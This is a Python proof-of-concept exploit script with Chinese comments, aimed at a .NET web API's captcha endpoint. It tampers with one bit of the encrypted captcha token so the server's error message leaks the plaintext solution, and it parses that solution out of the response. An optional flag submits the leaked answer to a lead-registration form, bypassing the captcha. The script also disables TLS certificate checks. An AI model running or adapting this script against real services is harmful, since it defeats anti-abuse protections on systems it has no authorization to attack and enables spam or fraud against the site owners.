#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TokenCaptcha 解密明文回显 -> captcha solution 泄露（.NET /wsClientePrime/api）
用法:
  python3 tokencaptcha_solution_leak.py https://<API_HOST>            # 只泄露答案（读）
  python3 tokencaptcha_solution_leak.py https://<API_HOST> --submit    # 拿到答案后回填提交（提交业务）
说明: 本脚本只做 bit-flip 触发异常回显，不改 solution 值本身；--submit 为可选主动动作。
"""
import sys, json, base64, re, random, ssl, urllib.request

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def post(base, path, body: dict, timeout=20):
    url = base.rstrip("/") + path
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method="POST", headers={
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": UA,
    })
    # ⚠ 本机若挂代理: urllib 会读环境变量; 需要时用 ProxyHandler({}) 关掉
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                         urllib.request.HTTPSHandler(context=ssl._create_unverified_context()))
    with opener.open(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")

def gen_captcha(base):
    st, txt = post(base, "/wsClientePrime/api/GenerateCaptcha", {})
    return json.loads(txt)["UniqueCode"]

def tamper(uc_b64, flip_offsets=(80, 90, 100, 70)):
    raw = bytearray(base64.b64decode(uc_b64))
    for off in flip_offsets:
        if off >= len(raw):
            continue
        t = bytearray(raw)
        t[off] ^= 0x01          # 破坏密文，令解密后 JSON 结构非法（不影响解密成功率的位置）
        return base64.b64encode(bytes(t)).decode()

def lead_body(token, captcha="00000"):
    return {"Nome": "a", "Cpf": "1", "Email": "a@b.c", "Telefone": "1",
            "Captcha": captcha, "TokenCaptcha": token, "Origem": "1"}

def leak(base):
    uc = gen_captcha(base)
    st, txt = post(base, "/wsClientePrime/api/CadastroLeadEvento", lead_body(tamper(uc)))
    print(f"[*] HTTP {st}  {txt[:400]}")
    m = re.search(r'\{\\?"solution\\?"\s*:\s*\\?"(.*?)\\?"', txt)
    if not m:
        print("[-] 未回显 solution：可能是翻转位置只砸了解密（未到 JSON 解析层），换偏移再试")
        return None, None
    solution = m.group(1)
    print(f"[+] solution = {solution!r}")
    return uc, solution

def submit(base, token, solution):
    st, txt = post(base, "/wsClientePrime/api/CadastroLeadEvento", lead_body(token, solution))
    print(f"[*] submit HTTP {st}  {txt[:400]}")
    return st, txt

if __name__ == "__main__":
    base = sys.argv[1]
    uc, sol = leak(base)
    if uc and sol and "--submit" in sys.argv:
        submit(base, uc, sol)